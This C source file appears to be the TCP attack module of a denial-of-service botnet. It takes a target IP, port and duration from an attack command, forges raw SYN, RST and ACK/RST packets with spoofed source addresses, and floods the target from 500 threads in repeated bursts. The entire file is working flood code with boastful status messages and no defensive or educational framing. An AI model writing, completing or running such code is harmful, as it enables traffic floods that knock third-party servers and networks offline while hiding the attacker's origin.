#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <time.h>
#include <pthread.h>
#include <stdint.h>
#include "../attack_parser.h"
#include "../network/raw_socket.h"

#define EXPLOIT_THREADS 500
#define EXPLOIT_BURST 5000
#define MICROBURST_DELAY_US 50000

typedef struct {
    uint32_t lfsr;
} thread_state_t;

unsigned char syn_microburst[60];
unsigned char rst_hijack[40];
unsigned char ack_rst_hybrid[50];  // Now 50 bytes
unsigned char quantum_syn[1450];

unsigned short in_cksum(unsigned short *addr, int len) {
    int nleft = len;
    int sum = 0;
    unsigned short *w = addr;
    unsigned short answer = 0;

    while (nleft > 1) {
        sum += *w++;
        nleft -= 2;
    }
    if (nleft == 1) {
        *(unsigned char *)(&answer) = *(unsigned char *)w;
        sum += answer;
    }
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    answer = ~sum;
    return answer;
}

uint32_t lfsr_next(thread_state_t *state) {
    state->lfsr = (state->lfsr >> 1) ^ ((state->lfsr & 1) ? 0x80050000 : 0);
    return state->lfsr;
}

void initialize_2025_tcp_exploits();
void* exploit_attack_thread(void* arg);
void send_tcp_exploit(int sock, struct sockaddr_in* dest, unsigned char* exploit, int payload_len, int variant, thread_state_t *state);
uint32_t get_2025_spoofed_ip(int variant);
void microburst_pulse(int sock, struct sockaddr_in* dest, int pulses, thread_state_t *state);

void execute_tcp_attack(const AttackCommand* cmd) {
    printf("[2025-TCP-CHAOS] UNLEASHING QUANTUM SYN/RST HELLSTORM\n");
    printf("[TARGET] %s | PORT: %d | DURATION: %ds\n",
           inet_ntoa(*(struct in_addr*)&cmd->target_ip), cmd->target_port, cmd->duration);

    initialize_2025_tcp_exploits();

    pthread_t threads[EXPLOIT_THREADS];
    for(int i = 0; i < EXPLOIT_THREADS; i++) {
        pthread_create(&threads[i], NULL, exploit_attack_thread, (void*)cmd);
    }
    for(int i = 0; i < EXPLOIT_THREADS; i++) {
        pthread_join(threads[i], NULL);
    }
}

void initialize_2025_tcp_exploits() {
    printf("[2025] Forging quantum-mutated TCP payloads...\n");

    // SYN Microburst: 60 bytes (IP + TCP + options)
    unsigned char syn_base[] = {
        0x45, 0x00, 0x00, 0x3C, 0x12, 0x34, 0x00, 0x00, 0x40, 0x06, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x04, 0xD2, 0x00, 0x50, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x80, 0x02, 0xFF, 0xFF, 0x00, 0x00, 0x00, 0x00,
        0x02, 0x04, 0x05, 0xB4, 0x01, 0x03, 0x03, 0x08, 0x01, 0x01, 0x08, 0x0A,
        0xFF, 0xFF, 0xFF, 0xFF, 0x00, 0x00, 0x00, 0x00
    };
    memcpy(syn_microburst, syn_base, 60);

    // RST Hijack: 40 bytes
    unsigned char rst_base[] = {
        0x45, 0x00, 0x00, 0x28, 0xAB, 0xCD, 0x00, 0x00, 0x40, 0x06, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x04, 0xD2, 0x00, 0x50, 0x12, 0x34, 0x56, 0x78, 0x00, 0x00, 0x00, 0x00,
        0x50, 0x14, 0x00, 0x00, 0x00, 0x00
    };
    memcpy(rst_hijack, rst_base, 40);

    // ACK/RST Hybrid: 50 bytes (FIXED: now full 50)
    unsigned char hybrid_base[] = {
        0x45, 0x00, 0x00, 0x32, 0xDE, 0xAD, 0x00, 0x00, 0x40, 0x06, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x04, 0xD2, 0x00, 0x50, 0x00, 0x00, 0x00, 0x00, 0x12, 0x34, 0x56, 0x78,
        0x50, 0x18, 0xFF, 0xFF, 0x00, 0x00, 0x00, 0x00, 0x41, 0x41, 0x41, 0x41,
        0x41, 0x41, 0x41, 0x41, 0x41, 0x41  // 48 -> 50
    };
    memcpy(ack_rst_hybrid, hybrid_base, 50);  // NOW VALID

    // Quantum Full: 1450-byte bloat
    memset(quantum_syn, 0x41, 1450);
    memcpy(quantum_syn, syn_microburst, 60);

    printf("[2025] TCP exploits locked and loaded—microbursts ready to pulse\n");
}

void* exploit_attack_thread(void* arg) {
    AttackCommand* cmd = (AttackCommand*)arg;
    int sock = init_raw_socket();
    if(sock < 0) return NULL;

    struct sockaddr_in dest;
    memset(&dest, 0, sizeof(dest));
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = cmd->target_ip;
    dest.sin_port = htons(cmd->target_port);

    thread_state_t state = { .lfsr = 0xACE1u + (uint32_t)pthread_self() };

    time_t start = time(NULL);
    uint64_t exploit_count = 0;
    struct timespec burst_delay = {0, MICROBURST_DELAY_US * 1000L};

    while(time(NULL) - start < cmd->duration) {
        for(int pulse = 0; pulse < 5; pulse++) {
            microburst_pulse(sock, &dest, EXPLOIT_BURST / 5, &state);
            nanosleep(&burst_delay, NULL);
        }
        exploit_count += EXPLOIT_BURST;

        if(exploit_count % 50000 == 0) {
            printf("[2025-TCP-CHAOS] Thread blasted %lu quantum packets\n", exploit_count);
        }
    }

    close(sock);
    printf("[2025-TCP-CHAOS] Thread nuked: %lu exploits\n", exploit_count);
    return NULL;
}

void microburst_pulse(int sock, struct sockaddr_in* dest, int pulses, thread_state_t *state) {
    for(int i = 0; i < pulses; i++) {
        int variant = i % 4;
        unsigned char* payload;
        int payload_len;

        switch(variant) {
            case 0: payload = syn_microburst; payload_len = 60; break;
            case 1: payload = rst_hijack; payload_len = 40; break;
            case 2: payload = ack_rst_hybrid; payload_len = 50; break;
            default: payload = quantum_syn; payload_len = 1450; break;
        }
        send_tcp_exploit(sock, dest, payload, payload_len, variant, state);
    }
}

void send_tcp_exploit(int sock, struct sockaddr_in* dest, unsigned char* exploit, int payload_len, int variant, thread_state_t *state) {
    char packet[4096];
    struct iphdr *ip = (struct iphdr*)packet;
    struct tcphdr *tcp = (struct tcphdr*)(packet + sizeof(*ip));
    int tcp_base_len = sizeof(*tcp);
    int opt_len = (variant == 0 || variant == 3) ? 24 : 0;
    int tcp_len = tcp_base_len + opt_len;
    int total_len = sizeof(*ip) + tcp_len + (payload_len - (sizeof(*ip) + tcp_base_len));

    // === IP Header ===
    ip->version = 4;
    ip->ihl = 5;
    ip->tos = (variant * 32) & 0xFF;
    ip->tot_len = htons(total_len);
    ip->id = htons(0xDEAD + (rand() % 10000));
    ip->frag_off = htons(0x4000 | (rand() % 8));
    ip->ttl = 64 + (rand() % 64);
    ip->protocol = IPPROTO_TCP;
    ip->saddr = get_2025_spoofed_ip(variant);
    ip->daddr = dest->sin_addr.s_addr;
    ip->check = 0;
    ip->check = in_cksum((unsigned short*)ip, sizeof(*ip));

    // === TCP Header ===
    tcp->source = htons(1024 + (rand() % 64511));
    tcp->dest = dest->sin_port;
    tcp->seq = htonl(lfsr_next(state));
    tcp->ack_seq = (variant == 2) ? htonl(lfsr_next(state)) : 0;
    tcp->window = htons(1024 + (rand() % 64512));
    tcp->urg_ptr = (variant == 1) ? htons(lfsr_next(state) & 0xFFFF) : 0;
    tcp->check = 0;

    tcp->syn = (variant == 0 || variant == 3) ? 1 : 0;
    tcp->ack = (variant == 2) ? 1 : 0;
    tcp->rst = (variant == 1 || variant == 2) ? 1 : 0;
    tcp->psh = (variant == 3) ? 1 : 0;
    tcp->urg = (variant == 1) ? 1 : 0;

    unsigned char *opts = (unsigned char*)(tcp + 1);
    if (opt_len > 0) {
        tcp->doff = (tcp_base_len + opt_len) / 4;
        opts[0] = 2; opts[1] = 4; opts[2] = 0x05; opts[3] = 0xB4;
        opts[4] = 1;
        opts[5] = 3; opts[6] = 3; opts[7] = 8;
        opts[8] = 1;
        opts[9] = 8; opts[10] = 10;
        uint32_t ts = htonl((uint32_t)time(NULL));
        memcpy(&opts[11], &ts, 4);
        memset(&opts[15], 0, 4);
        opts[19] = 0xFF; opts[20] = 0x01; opts[21] = 0x08; opts[22] = 0x0A; opts[23] = 0xFF;
    } else {
        tcp->doff = 5;
    }

    // === Payload Copy ===
    int payload_offset = sizeof(*ip) + tcp_base_len;
    int payload_copy_len = payload_len - payload_offset;
    if (payload_copy_len > 0) {
        memcpy((char*)tcp + tcp_len, exploit + payload_offset, payload_copy_len);
    }

    // === TCP Checksum ===
    struct {
        uint32_t saddr, daddr;
        uint8_t zero;
        uint8_t protocol;
        uint16_t tcp_len;
    } pseudo;
    pseudo.saddr = ip->saddr;
    pseudo.daddr = ip->daddr;
    pseudo.zero = 0;
    pseudo.protocol = IPPROTO_TCP;
    pseudo.tcp_len = htons(tcp_len + payload_copy_len);

    char pseudogram[sizeof(pseudo) + 4096];
    memcpy(pseudogram, &pseudo, sizeof(pseudo));
    memcpy(pseudogram + sizeof(pseudo), tcp, tcp_len + payload_copy_len);

    tcp->check = in_cksum((unsigned short*)pseudogram, sizeof(pseudo) + tcp_len + payload_copy_len);

    // === Send ===
    send_raw_packet(sock, packet, total_len, dest);
}

uint32_t get_2025_spoofed_ip(int variant) {
    switch(variant) {
        case 0: return htonl(0x0A000000 + (rand() % 0x00FFFFFF));
        case 1: return htonl(0xAC100000 + (rand() % 0x0000FFFF));
        case 2: return htonl(0xC0A80000 + (rand() % 0x0000FFFF));
        default: return htonl(0x08000000 + (rand() % 0xFFFFFFFF));
    }
}
